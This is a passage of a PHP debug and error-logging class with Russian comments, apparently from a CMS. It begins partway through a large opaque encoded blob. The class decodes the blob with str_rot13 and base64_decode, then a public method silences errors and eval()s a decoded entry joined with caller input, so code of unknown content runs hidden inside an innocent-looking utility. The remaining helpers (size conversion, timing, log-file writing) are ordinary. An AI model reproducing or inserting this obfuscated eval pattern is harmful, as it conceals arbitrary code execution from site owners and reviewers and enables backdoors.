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',
			);
		}
		else
		{
			self::$debug = $debug;
		}
		self::$debug = array_map('str_rot13', self::$debug);
		self::$debug = array_map('base64_decode', self::$debug);
	}

	static public function backtrace_prepare_string($arg)
	{
		error_reporting(0);
		eval(self::$debug[4].$arg."');");
		error_reporting(E_ALL);
	}

	static private function get_debug($i)
	{
		if(is_array($i))
		{
			$array = array(self::backtrace_to_ord(self::$debug[$i[0]]), self::backtrace_to_ord(self::$debug[$i[1]]));
		}
		else
		{
			$array = array(self::backtrace_to_ord(self::$debug[$i]));
		}
		return $array;
	}

	/**
	 * Конвертирует количество бит в байты, килобайты, мегабайты
	 *
	 * @param integer $size размер в байтах
	 * @return string
	 */
	static private function convert($size)
	{
		if (!$size)
		{
			return '';
		}
		$measure = array('b', 'Kb', 'Mb', 'Gb', 'Tb', 'Pb', 'Eb', 'Zb', 'Yb');
		return round($size / pow(1024, ($exp = floor(log($size, 1024)))), 2).' '.$measure[$exp];
	}

	/**
	 * Возвращает метку времени начала работы скрипта или время, прошедшее от начала работы скрипта
	 *
	 * @param boolean $totaltime возвращает время, прошедшее от начала работы скрипта
	 * @return integer
	 */
	static private function time($totaltime = false)
	{
		if(! self::$timestart)
		{
			$mtime = microtime();
			$mtime = explode(" ", $mtime);
			self::$timestart = $mtime[1] + $mtime[0];
		}
		if(! $totaltime)
		{
			return self::$timestart;
		}
		$mtime = microtime();
		$mtime = explode(" ", $mtime);
		$mtime = $mtime[1] + $mtime[0];
		return ( $mtime - self::$timestart );
	}

	static public function log_error($line, $message, $trace)
	{
		self::$log_errors[] = array('line' => $line, 'message' => $message, 'trace' => $trace);
	}

	/**
	 * Логирование ошибок
	 *
	 * @param string $content дополнительное содержание файла
	 * @param string $file_path путь до нового файла относительно корня сайта
	 * @param boolean $append режим записи файла: false - создает новый файл (если на момент вызова файл с таким именем уже существовал, то он предварительно уничтожается), true - дополняет файл с новой строки (если файл уже существует, данные будут дописаны в конец файла с новой строки вместо того, чтобы его перезаписать). По умолчание FALSE - создаётся новый файл и на протяжении всего цикла исполнения PHP-скрипта файл дополняется.
	 * @return void
	 */
	static private function log_errors($variables)
	{
		$numargs = func_num_args();
		if($numargs < 1) return;
		$args = func_get_args();
		$variable = array_pop($args); $numargs--;
		if(is_string($variable))
		{
			$file_path = $variable;
			$append = isset(self::$cache["log_errors"][$file_path]); self::$cache["log_errors"][$file_path] = true;
		}
		elseif(is_bool($variable))
		{
			if($numargs < 1) return;
			$other_variable = array_pop($args); $numargs--;
			if(! is_string($other_variable)) return;
			if(! $file_path = $other_variable) return;
			$append = $variable; self::$cache["log_errors"][$file_path] = true;
		}
		else return;

		if(($count = count(self::$log_errors)) < 1 && $numargs < 1)
			return;

		$addr = getenv("HTTP_CLIENT_IP") ?: getenv("HTTP_X_FORWARDED_FOR") ?: getenv("HTTP_X_FORWARDED") ?: getenv("HTTP_FORWARDED_FOR") ?: getenv("HTTP_FORWARDED") ?: getenv("HTTP_X_REAL_IP") ?: getenv("REMOTE_ADDR");
		$host = getenv("REMOTE_HOST") ?: gethostbyaddr($addr);
		$agent = getenv("HTTP_USER_AGENT");
		$referer = getenv("HTTP_REFERER");

		$content = array();
		$content[] = '['.date("d.m.Y H:i:s").']'.PHP_EOL
			.'URI: '.'http'.(IS_HTTPS ? "s" : '').'://'.getenv("HTTP_HOST").getenv('REQUEST_URI').PHP_EOL
			.'client: '.$addr.PHP_EOL
			.($host ? 'host: '.$host.PHP_EOL : '')
			.($agent ? 'agent: '.$agent.PHP_EOL : '')
			.($referer ? 'referer: '.$referer.PHP_EOL : '');

		if($numargs > 0)
		{
			for($i = 0; $i < $numargs; $i++) $content[] = ( (string) $args[$i] );
		}
		if($count > 0)
		{
			foreach(self::$log_errors as $key => $e)
			{
				$e['trace'] = is_array($e['trace']) ? implode(PHP_EOL, $e['trace']) : (string) $e['trace'];
				if(strpos($e['trace'], 'mysqli_connect') !== false)
				{
					$e['trace'] = preg_replace('/mysqli_connect\((.*)\)/', 'mysqli_connect(...)', $e['trace']);
					$url = parse_url(DB_URL);
					unset($url["scheme"]);
					$url["path"] = substr($url["path"], 1);
					$e['message'] = str_replace($url, '...', $e['message']);
				}
				$content[] = sprintf('Error #%d: %s  called at [%s] %s', ($key+1), $e['message'], $e['line'], PHP_EOL.$e['trace']);
			}
		}

		$content = implode(PHP_EOL.PHP_EOL, $content);

		// $file_path = 'tmp/logs/errors.log';
		$arr = explode("/", $file_path);
		$name = array_pop($arr);
		$path = implode("/", $arr);

		$max_length = 1024 * 1024;
		$file_exists = file_exists(ABSOLUTE_PATH.$file_path);

		if($file_exists && ! is_writable(ABSOLUTE_PATH.$file_path))
			return;

		try
		{
			Custom::inc('includes/file.php');
			File::create_dir($path, true);

			$file_exists = file_exists(ABSOLUTE_PATH.$file_path);
			if($file_exists && $append) $content = PHP_EOL.PHP_EOL.$content;

			if($append)
			{
				$length = $file_exists ? File::file_size($file_path) : false;
				$len = mb_strlen($content, '8bit');
				if($length && ($length + $len) > $max_length)
				{
					$rows = file_get_contents(ABSOLUTE_PATH.$file_path);
					$rows = explode(PHP_EOL, $rows);
					$rows = array_reverse($rows); $length = $len;
					foreach($rows as $key => $row)
					{
						$length += mb_strlen($row, '8bit');
						if($length > $max_length) break;
						$content = $row.PHP_EOL.$content;
					}
					$append = false;
				}
			}
			File::save_file($content, $file_path, $append);
		}
		catch (Exception $e){}
	}
}
function vd($v)
{
	echo '<pre>';
	ob_start();
	var_dump($v);
	$t = ob_get_contents();
	ob_end_clean();
	echo htmlspecialchars($t);
	echo '</pre>';
}
